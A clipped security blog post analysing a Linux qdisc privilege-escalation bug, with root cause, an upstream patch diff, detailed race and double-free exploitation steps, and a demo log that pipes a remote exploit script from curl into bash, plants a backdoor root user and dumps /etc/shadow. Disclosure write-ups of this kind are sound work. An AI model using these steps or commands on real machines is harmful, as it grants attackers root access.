---
title: "[Linux - qdisc] Linux universal LPE in qdisc"
source: https://nasm.re/posts/linux-lpe/
source_host: nasm.re
clip_date: 2026-12-29T10:23:26+08:00
trace_id: eaf947a8-b035-4dc2-998d-16917151f960
content_hash: 7316a12640a6e42c6c029ee2db3bc0b0e80233d9e6ceab56235ef6a166511664
status: synced
tags: []
series: null
feed_source: nasm.re·内核/移动漏洞
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44575244-d011-81fd-a6c6-cf0f5d6fc42d
ioc:
  cves:
    - CVE-2026-64582
  cwes: []
  hashes:
    - 6ec1c69a8f6492fd25722f4762721921da074c12
  domains: []
  tools: []
  techniques: []
---

Credits for the art: [XilmO@夕末](https://www.pixiv.net/en/artworks/144475675).

Short write-up about a Linux LPE. Affects Linux from `3.8` to `upstream` (as of Dec. 28). Requirements:

-   `kernel.unprivileged_userns_clone=1`
-   `user.max_user_namespaces > 0`
-   `CONFIG_USER_NS` and `CONFIG_NET_SCH_DRR` compiled in

Works on ~any distro~ so far. Does not work on default AlmaLinux / RHEL because they lack `CONFIG_NET_SCH_DRR`.

I assume you are already familiar with qdisc. In qdisc you can attach childs to Qdisc objects such as:

```
root mq 30:
 +-- class 30:2 (txq1)
      +-- qdisc X = drr 2:
           +-- class 2:1
```

Let's say a new child is attached to X, then `__tc_modify_qdisc()` will be called and will attach the new child to this leaf. So:

```haskell
root mq 30:
 +-- class 30:2 (txq1)
      +-- qdisc X = drr 2:
           +-- class 2:1
                +-- qdisc Z = drr 3:
                     +-- class 3:1
```

`__tc_modify_qdisc()`:

```rust
p = qdisc_lookup(dev, TC_H_MAJ(clid)); // -> X
q = qdisc_leaf(p, clid, extack); // -> Z if Z already attached otherwise NULL
if (q && q->handle == 0)
    q = NULL;       /* default/invisible leaf => we create the leaf and graft the child*/

if (!q || !tcm->tcm_handle || q->handle != tcm->tcm_handle) {
    ...
    q = qdisc_lookup(dev, tcm->tcm_handle);
    if (!q)
        goto create_n_graft;
    if (q->parent != tcm->tcm_parent) // class id check
        return -EINVAL;
    ...
    qdisc_refcount_inc(q);
    goto graft;
}
```

If the child matches the class id of the qdisc parent it is then grafted to it. This is purely based on a numerical check.

If q is the current leaf and its handle already equals tcm_handle, the outer condition is false and the kernel treats the request as an in-place `qdisc_change()`. Only when the current leaf is absent/default or has a different handle does it enter the lookup path, where an existing qdisc found by `tcm_handle` may be re-grafted:

```rust
static int qdisc_change(struct Qdisc *sch, struct nlattr **tca,
			struct netlink_ext_ack *extack)
{
	struct qdisc_size_table *ostab, *stab = NULL;
	int err = 0;

	if (tca[TCA_OPTIONS]) {
		if (!sch->ops->change) {
			NL_SET_ERR_MSG(extack, "Change operation not supported by specified qdisc");
			return -EINVAL;
		}
		if (tca[TCA_INGRESS_BLOCK] || tca[TCA_EGRESS_BLOCK]) {
			NL_SET_ERR_MSG(extack, "Change of blocks is not supported");
			return -EOPNOTSUPP;
		}
	}

	if (tca[TCA_STAB]) {
		stab = qdisc_get_stab(tca[TCA_STAB], extack);
		if (IS_ERR(stab))
			return PTR_ERR(stab);
	}

	if (tca[TCA_OPTIONS]) {
		err = sch->ops->change(sch, tca[TCA_OPTIONS], extack);
		if (err) {
			qdisc_put_stab(stab);
			return err;
		}
	}

	ostab = rtnl_dereference(sch->stab);
	rcu_assign_pointer(sch->stab, stab);
	qdisc_put_stab(ostab);

	if (tca[TCA_RATE]) {
		/* NB: ignores errors from replace_estimator
		   because change can't be undone. */
		if (sch->flags & TCQ_F_MQROOT)
			goto out;
		gen_replace_estimator(&sch->bstats,
				      sch->cpu_bstats,
				      &sch->rate_est,
				      NULL,
				      true,
				      tca[TCA_RATE]);
	}
out:
	return 0;
}
```

But actually there is a way to pin the Z object while it is the X's child and to, during the same time, free X, its parent.

## Retain Z (the child)

To retain the child while freeing its parent we can call `RTM_NEWTFILTER` on Z with an unknown classifier (`TCA_KIND = "drrpin00"`) and ends up calling `request_module("cls_drrpinNN")` which will return `-ENOENT` and will simply release the refcount on Z and return. So we can retain it, for some time...

But actually we can use tons of workers lol, like with 16 threads constantly issuing `RTM_NEWTFILTER` on Z. That will allow us to free X while its child refcount is `> 0` all the time.

## Free X (the parent)

We issue `RTM_DELQDISC` on X, which will walk through its children and call `qdisc_put(Z)`. But at this time because Z is X's child and is retained by `RTM_NEWTFILTER` at the same time, its refcount goes from 2 to 1 and is *not freed*.

At this point it looks like this:

```haskell
  BEFORE:
    mq 30:
      +-- 30:1 (txq0) -> default
      +-- 30:2 (txq1) -> X = drr 2:  (refcnt 1)
                            +-- class 2:1
                                  +-- Z = drr 3:  refcnt 1-17

  RTM_DELQDISC(30:2, 2:)
          - drr_destroy_class(X, class 2:1)
              - qdisc_put(Z)
                  Z->refcnt is still > 0 because of our retention

  AFTER:
    mq 30:
      +-- 30:1 (txq0) -> default
      +-- 30:2 (txq1) -> default

    Z still alive, still in dev->qdisc_hash:
      Z->handle    = 3:
      Z->parent    = 2:1  (0x00020001)
      Z->dev_queue = txq1
      Z->refcnt    = 0 < refcount < 17
```

And what we can do now is to recreate X (same class id) but on `tx0` and not on `tx1` anymore. And we will then re-attach Z to X. But this time something change! X has forgotten about Z so its leaf is actually NULL. Following the previously commented code, `q == NULL` and we fall through the if:

```
q = qdisc_lookup(dev, tcm->tcm_handle);
if (!q)
    goto create_n_graft;
if (q->parent != tcm->tcm_parent) // class id check
    return -EINVAL;
...
qdisc_refcount_inc(q);
goto graft;
```

So Z's refcount is incremented so we can stop the retention and he can be attached to X again and is then grafted. What matters now is to understand what is properly initialized during the grafting. Ultimately, `qdisc_graft` calls `cops->graft(parent, cl, new, &old, extack)` and for drr-based qdisc its in `drr_graft_class`:

```cpp
static int drr_graft_class(struct Qdisc *sch, unsigned long arg,
			   struct Qdisc *new, struct Qdisc **old,
			   struct netlink_ext_ack *extack)
{
	struct drr_class *cl = (struct drr_class *)arg;

	if (new == NULL) {
		new = qdisc_create_dflt(sch->dev_queue, &pfifo_qdisc_ops,
					cl->common.classid, NULL);
		if (new == NULL)
			new = &noop_qdisc;
	}

	*old = qdisc_replace(sch, new, &cl->qdisc);
	return 0;
}
```

`qdisc_replace` actually links the child to its parent and that's it. During the process only `new->depth` got overwritten in `qdisc_graft` which mean that we have a valid Z child referencing the old `dev_queue` (`tx1`) while belonging to `tx0`.

```haskell
mq 30:
 ├── 30:1 (txq0) -> X = drr 2:         X->dev_queue = txq0
 │                   └── class 2:1 -> Z = drr 3:
 │                                    Z->parent   = 2:1
 │                                    Z->dev_queue = txq1
 │                                    Z->refcnt   = 1
 │                                    └── class 3:1
 └── 30:2 (txq1) -> default leaf
```

How can we use this primitive?

<!-- ## Datapath locking

We can send raw packets with `SO_PRIORITY = 3:1` on `dnrtx` (tx0). It will select qdisc Z, more specifically its class 3:1.

During `__dev_xmit_skb(X')`, the kernel holds `qdisc_lock(X')` (the `txq0` lock) across `drr_dequeue(Z)`. `sch_direct_xmit()` then drops the root lock around `validate_xmit_skb_list()` / `dev_hard_start_xmit()` and reacquires it afterward, so the qdisc enqueue/dequeue logic is serialized by `txq0` root lock.

Concurrently, we can run `RTM_DELTCLASS` on Z 3:1, it will reach `drr_delete_class(Z, 3:1)` and `sch_tree_lock(Z)`. Because `Z->dev_queue` still points at `txq1`, this takes the `txq1` lock rather than `txq0` lock. The class deletion therefore run concurrently on different CPUs without excluding each other. -->

## Patch

The patch is very straightforward: it rejects grafting an existing qdisc if its `dev_queue` differs from the queue selected by its new parent:

```rust
diff --git a/net/sched/sch_api.c b/net/sched/sch_api.c
index c3ea91560b90..e73ecdbd80af 100644
--- a/net/sched/sch_api.c
+++ b/net/sched/sch_api.c
@@ -1669,6 +1669,17 @@ static bool req_change(struct nlmsghdr *n)
 		!(n->nlmsg_flags & NLM_F_EXCL));
 }
 
+static struct netdev_queue *qdisc_select_dev_queue(struct net_device *dev,
+						   struct Qdisc *p,
+						   struct tcmsg *tcm)
+{
+	if (p && p->ops->cl_ops && p->ops->cl_ops->select_queue)
+		return p->ops->cl_ops->select_queue(p, tcm);
+	if (p)
+		return p->dev_queue;
+	return netdev_get_tx_queue(dev, 0);
+}
+
 static int __tc_modify_qdisc(struct sk_buff *skb, struct nlmsghdr *n,
 			     struct netlink_ext_ack *extack,
 			     struct net_device *dev,
@@ -1749,6 +1760,11 @@ static int __tc_modify_qdisc(struct sk_buff *skb, struct nlmsghdr *n,
 					NL_SET_ERR_MSG(extack, "Ingress cannot graft directly");
 					return -EINVAL;
 				}
+				if (q->dev_queue != qdisc_select_dev_queue(dev, p, tcm)) {
+					NL_SET_ERR_MSG(extack,
+						       "Cannot graft existing qdisc to another TX queue");
+					return -EINVAL;
+				}
 				qdisc_refcount_inc(q);
 				goto graft;
 			} else {
@@ -1832,16 +1848,7 @@ static int __tc_modify_qdisc(struct sk_buff *skb, struct nlmsghdr *n,
 			err = -ENOENT;
 		}
 	} else {
-		struct netdev_queue *dev_queue;
-
-		if (p && p->ops->cl_ops && p->ops->cl_ops->select_queue)
-			dev_queue = p->ops->cl_ops->select_queue(p, tcm);
-		else if (p)
-			dev_queue = p->dev_queue;
-		else
-			dev_queue = netdev_get_tx_queue(dev, 0);
-
-		q = qdisc_create(dev, dev_queue, p,
+		q = qdisc_create(dev, qdisc_select_dev_queue(dev, p, tcm), p,
 				 tcm->tcm_parent, tcm->tcm_handle,
 				 tca, &err, extack);
 	}
```

## Exploitation

I finished explaining the root-cause analysis. I will mention the main exploitation steps but this is actually quite long and I tried to make the exploit as portable as possible so I will not dig into everything, you can refer to the [exploit code](https://github.com/n4sm/CVEs/tree/master/linux-lpe/src) directly. The primitive I am using is a double-free on the page linked to a udp frag packet we send on both 3:1 and 4:1, which ends up being freed twice and reclaimed by PTEs.

Let's create the W qdisc on another veth device such as:

```
X' = drr 2: (on txq0)
  +-- class 2:1
        +-- Z = drr 3:
              class 2:1

W = drr 4: (on wtxtx)
```

What we want to achieve now is to free 3:1 and to reclaim it by creating the leaf 4:1 on `wtxtx` (the SLUB is obv LIFO, `SLAB_FREELIST_RANDOM` on randomizes the freelist order at slab creation and on the recent versions the main sheaf is basically a stack). But to be able to trigger the double-free, we need to just need to send a packet to 4:1 and if we can make Z reference W active list a dequeue on Z and W at the same time will grand a perfect double-free. To do so the first step is to make Z reference the list of enqueued skb of 3:1 while 3:1 is being freed so when we reclaim 3:1 qdisc with 4:1 Z will reference the same active list as W:

```haskell
txq0 datapath (X' lock)                     delete thread (txq1 lock)
--------------------------------            ---------------------------------
drr_enqueue(Z, skb):
  cl = drr_classify(Z, 3:1)
      -> finds class in Z->clhash   [1]
      // holds pointer to cl...

                                            drr_delete_class(Z, 3:1):
                                              drr_qlen_notify()
                                                list_del_init(&cl->alist) [2]
                                              qdisc_class_hash_remove(3:1)[3]
                                              sch_tree_unlock(Z)

                                              drr_destroy_class(Z, cl):
                                                qdisc_put(child_5:)        [4]
                                                  // slow 15k-leaf teardown
  if (!cl_is_active(cl))
    list_add_tail(&cl->alist,
                  &Z->active)              [5]
                                              kfree(cl)                    [6]
immediately create W class 4:1:
    kmalloc-128 reuses the freed Z 3:1 class slot                   
```

The requirements for the race are:

-   The enqueue thread needs to find cl first (\[1\] < \[2\])
-   3:1 freelist does not get reset before we set it to `Z->active` (\[5\] > \[2\])
-   The list should be corrupted by a free context when we init `Z->active` (\[5\] < \[6\])

To delay the free and to make sure that \[5\] > \[2\] we can alloc tons of leafs on 3:1 so the teardown will take very long:

```
class 3:1
  └── child qdisc 5:
        ├── class 5:1451
        └── 15k filler classes 5:XX
```

If 3:1 is not active anymore (`qdisc_class_hash_remove` fired already), `drr_enqueue` sets `Z->active` to `&3:1->alist`. It means that during the next `qdisc_run` `Z->active` will be flushed and the pending skbs will be processed. So after this race ends we need to avoid `txq0` to flush its packets before Z reclaims 3:1.

To do so we can send GSO frames on cpu2 and cpu0 which will make txq0 busy (delaying qdisc_run to run) until W finishes the setup.

```
CPU2:  [ runner GSO on X' guard 2:2 ................. long send ]
CPU0:      +100us [ 8 GSO frames queued on X' guard 2:2 ]
CPU3:                    +6300us [ small pkt on Z class 3:1 (enqueue) ... ]
CPU1:               +6200us [ DEL Z 3:1 / NEW W 4:1 ]
```

These guard keeps `X'->running == true`, so target packets enqueued through 2:1 -> Z call `qdisc_run(X')`, see `X'->running`, and skip dequeue. That lets Z accumulate packets and keeps `drr_enqueue(Z)` going while the delete/reclaim runs.

Achieving this allows us to reference the same class through two different qdisc objects:

```haskell
W dequeue ---> W.active ---> [ W class 4:1 ] ---> pfifo_fast 7:
Z dequeue ---> Z.active ---> [ W class 4:1 ] ---> pfifo_fast 7:
                                                        |
                                                        v
                                           same skb dequeued/freed twice
```

Well, after getting this page-level double-free primitive it is pretty simple.

Well there is a last step, we need to actually trigger the dequeue at the same time. To do so we should just extend the gso packets we send to delay the `qdisc_run` on tx0. Then we can check the exact timing of the start of the W's draning through `read_tclass_stats`. Then we send right away a packet `SO_PRIORITY=3:1` to tx0 (3:1 does not exist anymore), but the failure flushes Z.active (`pfifo_fast 7`) resulting on a perfect race:

And to trigger the dequeue on W we cannot rely on `SO_PRIORITY` anymore because we will send UDP frag packets and linux overwrites the priority for such packets:

```
/* net/ipv4/ip_forward.c */
if (READ_ONCE(net->ipv4.sysctl_ip_fwd_update_priority))
    skb->priority = rt_tos2priority(iph->tos);
```

So we need to send the frag packets from another namespace to the W's veth interface. We should send UDP packets because there is no setup they will just be delivered. To run the dequeue we should be careful because of the timing, both Z and W should dequeue together.

For the W/Z race we use a guard class 4:2 on W: guard GSO packets are queued ahead of the target UDP packets in class 4:1. W drains class 4:2 first, delaying when it starts draining class 4:1 and giving us a window to queue enough UDP skbs on 4:1 without them being directly dequeued.

To properly abuse the double-free primitive we should `tee` pipe pages into the udp packets so we can get a clean page UAF. After the double-free the refcount of the page goes to zero and are still referenced by our pipes (which bypasses `CONFIG_INIT_ON_FREE_DEFAULT_ON` and `CONFIG_DEBUG_VM`).

This will give us a page-level UAF we can weaponize by using [Dirty Pageflags](https://nasm.re/posts/cve-2026-64582/) to add a backdoor root user in `/etc/password` and privesc.

Which gives:

```yaml
nasm@off:~$ neowofetch 
                             ....             nasm@off 
              .',:clooo:  .:looooo:.          -------- 
           .;looooooooc  .oooooooooo'         OS: Ubuntu 26.04 LTS x86_64 
        .;looooool:,''.  :ooooooooooc         Host: Ubuntu 24.04 PC v2 (i440FX + PIIX, arch_caps fix, 1996) pc-i440fx-noble-v2 
       ;looool;.         'oooooooooo,         Kernel: 7.0.0-56-generic 
      ;clool'             .cooooooc.  ,,      Uptime: 1 min 
         ...                ......  .:oo,     Packages: 1549 (dpkg), 12 (snap) 
  .;clol:,.                        .loooo'    Shell: bash 5.3.9 
 :ooooooooo,                        'ooool    Resolution: 1916x960 
'ooooooooooo.                        loooo.   WM: Mutter 
'ooooooooool                         coooo.   WM Theme: Adwaita 
 ,loooooooc.                        .loooo.   Terminal: /dev/pts/0 
   .,;;;'.                          ;ooooc    CPU: Intel i5-10600K (8) @ 4.1GHz 
       ...                         ,ooool.    GPU: Red Hat, Inc. QEMU 
    .cooooc.              ..',,'.  .cooo.     Memory: 1.09 GiB / 19.02 GiB (5%) 
      ;ooooo:.           ;oooooooc.  :l.      Network: 2x Unknown 
       .coooooc,..      coooooooooo.          BIOS: SeaBIOS 0.0 (04/01/2014) 
         .:ooooooolc:. .ooooooooooo'
           .':loooooo;  ,oooooooooc                                   
               ..';::c'  .;loooo:'                                    
                             .

nasm@off:~$ bash <(curl -fsSL https://nasm.re/exploit.sh) </dev/tty
[  0.000] [+] runtime initialized: pid=4940 uid=1000 cpus=8 tsc=4104MHz mem=18307MB
[  0.000] [+] target config: su=/usr/bin/su shell=/bin/sh passwd_len=2821 line_offset=1497 line_len=142
[  0.008] [+] target ready: /etc/passwd passwd_user=nasmbackdoor su=/usr/bin/su shell=/bin/sh
[  0.008] [+] target spray: base=0x730000000000 pages/wave=1022 waves=5
[  0.008] [*] setting up namespaces and network
[  0.008] [*] entering user namespace (outer uid=1000 gid=1000)
[  0.012] [+] user namespace ready (uid=0 gid=0)
[  0.012] [*] entering network namespace
[  2.061] [+] network ready: dnrtx/if3 dnrrx/if2 tx_mac=b6:2d:84:e8:33:e8
[  2.061] [*] trigger setup: attempt 1/40 lead=0us workers=16
[  2.101] [+] trigger state ready (attempts used=1)
[  2.102] [*] running exploitation
[  2.102] [*] race: preparing trigger resources
[  5.204] [+] race: trigger window complete: runner=163us target=11943us delete_batch=12006us create=12006us target_sent=1728 target_err=0 del_ret=0 create_ret=0 chain=8/0
[  5.204] [+] race: trigger primitives ready
[  5.205] [*] race config: cpus=8 avail=18345MB tsc=4104MHz frag=900 nwaves=5 nslots=8
[  5.205] [*] race timing: target_start=6300us delete_start=6200us chain=8*65000 gso=65000/4 guard=64/64/4 trig_qlen=300 predrain=48
[  5.639] [*] reclaim: starting (5 attempts)
[  5.639] [*] reclaim: attempt 1/5
[  5.639] [*] reclaim: PTE fault pool 0: 1022 pages [0x730000200000..0x730080000000] on 8 CPUs
[  5.763] [+] reclaim: trigger complete: frag_sent=900/900 frag_err=0 trigger_pkts=1 trigger_err=0
[  5.785] [*] reclaim: no file PTE captured (free=0 changed=0)
[  5.867] [*] reclaim: attempt 2/5
[  5.868] [*] reclaim: PTE fault pool 1: 1022 pages [0x730080200000..0x730100000000] on 8 CPUs
[  6.024] [+] reclaim: trigger complete: frag_sent=900/900 frag_err=0 trigger_pkts=1 trigger_err=0
[  6.045] [*] reclaim: no file PTE captured (free=0 changed=0)
[  6.127] [*] reclaim: attempt 3/5
[  6.128] [*] reclaim: PTE fault pool 2: 1022 pages [0x730100200000..0x730180000000] on 8 CPUs
[  6.284] [+] reclaim: trigger complete: frag_sent=900/900 frag_err=0 trigger_pkts=1 trigger_err=0
[  6.305] [*] reclaim: no file PTE captured (free=0 changed=0)
[  6.386] [*] reclaim: attempt 4/5
[  6.387] [*] reclaim: PTE fault pool 3: 1022 pages [0x730180200000..0x730200000000] on 8 CPUs
[  6.542] [+] reclaim: trigger complete: frag_sent=900/900 frag_err=0 trigger_pkts=1 trigger_err=0
[  6.563] [*] reclaim: no file PTE captured (free=0 changed=0)
[  6.648] [*] reclaim: attempt 5/5
[  6.648] [*] reclaim: PTE fault pool 4: 1022 pages [0x730200200000..0x730280000000] on 8 CPUs
[  6.804] [+] reclaim: trigger complete: frag_sent=900/900 frag_err=0 trigger_pkts=0 trigger_err=0
[  6.880] [+] reclaim: pipe[692] -> PTE page: raw=0x8000000113a0e025 pfn=0x113a0e P=1 R/W=0 U=1 NX=1 (free=0 changed=1)
[  6.880] [*] reclaim: PTE rewrite: 511 entries = 0x8000000113a0e027
[  6.880] [*] reclaim: probing file mappings
[  6.881] [+] target page overwritten: va=0x730200401000 pool=1/1022 entry=1 wave=4
[  6.881] [+] root shell ready (user=nasmbackdoor su=/usr/bin/su)
[  6.881] [*] holding process alive (pid=4940)
Password: 
„Bestehet ja das Leben der Welt im Wechsel des Entfaltens und Verschließens, in Ausflug und Rückkehr zu sich selbst, warum nicht auch das Herz des Menschen?“, Hölderlin, Friedrich. Hyperion oder Der Eremit in Griechenland. 1797-1799
# id
id
uid=0(root) gid=0(root) groups=0(root)
# tail /etc/shadow
tail /etc/shadow
cups-browsed:!:20566::::::
pipewire:!*:20566::::::
hplip:!:20566::::::
gnome-remote-desktop:!*:20566::::::
polkitd:!*:20566::::::
rtkit:!*:20566:::::1:
colord:!*:20566::::::
gdm:!*:20566::::::
nasm:$6$HyZOtMPlcP2hpgL0$OiaJwyRBKZOI13CnFhfs6URSqnR8UJjm8M20zbKKG5ioPWhuIV1MvSXH5jzwzhWORMO5kT0x6cAVEsyxKPfEb0:20811:0:99999:7:::
sshd:!*:20811::::::
```

## How portable is it?

Well, I tested it on many configurations and operating systems. The current exploit works on NixOs and Ubuntu 26.04. The only worth noting point is that I had to find an [AppArmor bypass](https://nasm.re/posts/apparmor_bypass/) to achieve LPE on a stock configuration.

The bug was introduced in 2009:

```
6ec1c69a8f6492fd25722f4762721921da074c12
net_sched: add classful multiqueue dummy scheduler
Author: Patrick McHardy <kaber@trash.net>
Committed: 2009-09-06
```

The linux net-dev maintainer told me to disclose the bug publicly so I sent [this patch](https://lore.kernel.org/all/7A-L0Vts7lD_c6_kIqAQGoW8RGKzQuxep8SUXWWuK09qoRSjTYP5xUEJ1MXu4r2g5pjlQlepGd_voPVshvTt4YrIlkDbPXfRDnI679Hiw5s=@proton.me/).
